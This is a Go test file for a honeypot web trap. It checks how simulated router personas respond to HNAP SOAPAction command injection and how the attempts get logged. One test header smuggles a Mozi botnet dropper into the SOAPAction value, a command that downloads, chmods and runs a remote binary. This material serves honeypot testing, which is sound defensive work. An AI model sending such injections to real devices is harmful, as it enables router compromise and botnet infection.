package webtrap

import (
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/env/debianriscv"
	"github.com/tstromberg/confuSSHion/pkg/holodeck"
	"github.com/tstromberg/confuSSHion/pkg/store"
)

type shortBody struct{ io.Reader }

func (b shortBody) Read(p []byte) (int, error) {
	n, err := b.Reader.Read(p)
	if err == io.EOF {
		return n, io.ErrUnexpectedEOF
	}
	return n, err
}
func (shortBody) Close() error { return nil }

func TestHNAPShortBodyReplay(t *testing.T) {
	persona, err := debianriscv.New(nil, debianriscv.Config{Hostname: "hnap-test"})
	if err != nil {
		t.Fatal(err)
	}
	st, err := store.Open(t.Context(), "")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = st.Close() })
	srv := &Server{Runner: holodeck.New(holodeck.Config{Env: persona, Store: st}), Port: 80, DeviceFixtures: true}
	const envelope = `<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><AddPortMapping xmlns="http://purenetworks.com/HNAP1/"/></soap:Body></soap:Envelope>`
	send := func(body string, short bool) *httptest.ResponseRecorder {
		req := httptest.NewRequest(http.MethodPost, "/HNAP1/", strings.NewReader(body))
		req.RemoteAddr = "192.0.2.1:1234"
		req.Header.Set("SOAPAction", "http://purenetworks.com/HNAP1/`echo hnap-marker`")
		if short {
			req.Body = shortBody{strings.NewReader(body)}
		}
		rec := httptest.NewRecorder()
		srv.ServeHTTP(rec, req)
		return rec
	}
	for _, short := range []bool{false, true} {
		rec := send(envelope, short)
		if rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), "AddPortMappingResult>OK") {
			t.Fatalf("short=%t: response %d %q", short, rec.Code, rec.Body.String())
		}
	}
	if rec := send(envelope[:len(envelope)-20], true); rec.Code != http.StatusBadRequest {
		t.Fatalf("truncated XML: got %d", rec.Code)
	}
	sessions, err := st.ListSessions(t.Context(), 10)
	if err != nil {
		t.Fatal(err)
	}
	var found int
	for _, session := range sessions {
		if session.AuthMethod != "http/hnap-soapaction" {
			continue
		}
		events, err := st.ListEvents(t.Context(), session.SID)
		if err != nil {
			t.Fatal(err)
		}
		for _, event := range events {
			if event.Kind == "cmd" && event.Input == "echo hnap-marker" && strings.Contains(event.Output, "hnap-marker") {
				found++
			}
		}
	}
	if found != 2 {
		t.Fatalf("got %d simulated command events, want 2", found)
	}
	requests, err := st.ListUnsyncedRequestRecords(t.Context(), 10)
	if err != nil {
		t.Fatal(err)
	}
	var incomplete bool
	for _, request := range requests {
		if request.Status == http.StatusOK && !request.BodyComplete && request.SessionSID != "" {
			incomplete = true
		}
	}
	if !incomplete {
		t.Fatal("successful short body was not audited as incomplete")
	}
}

// TestHNAPOnlyOnDevices checks that a persona without device fixtures answers
// HNAP as its own application would, recording the command unrouted.
func TestHNAPOnlyOnDevices(t *testing.T) {
	persona, err := debianriscv.New(nil, debianriscv.Config{Hostname: "hnap-test"})
	if err != nil {
		t.Fatal(err)
	}
	st, err := store.Open(t.Context(), "")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { st.Close() }) //nolint:errcheck // in-memory store
	srv := &Server{Runner: holodeck.New(holodeck.Config{Env: persona, Store: st}), Port: 80}
	const envelope = `<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><AddPortMapping xmlns="http://purenetworks.com/HNAP1/"/></soap:Body></soap:Envelope>`
	req := httptest.NewRequest(http.MethodPost, "/HNAP1/", strings.NewReader(envelope))
	req.RemoteAddr = "192.0.2.1:1234"
	req.Header.Set("SoapAction", "http://purenetworks.com/HNAP1/`cd /tmp && wget http://192.0.2.9/Mozi.m && chmod 777 Mozi.m && ./Mozi.m`")
	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, req)
	if strings.Contains(rec.Body.String(), "AddPortMapping") {
		t.Fatalf("non-device persona answered HNAP: %d %q", rec.Code, rec.Body.String())
	}
	sessions, err := st.ListSessions(t.Context(), 10)
	if err != nil {
		t.Fatal(err)
	}
	var unrouted bool
	for _, session := range sessions {
		if session.AuthMethod == "http/hnap-soapaction" {
			t.Fatalf("non-device persona ran the HNAP command as a router: %+v", session)
		}
		unrouted = unrouted || session.AuthMethod == "http/unrouted-injection"
	}
	if !unrouted {
		t.Fatal("HNAP command was not recorded as an unrouted injection")
	}
}
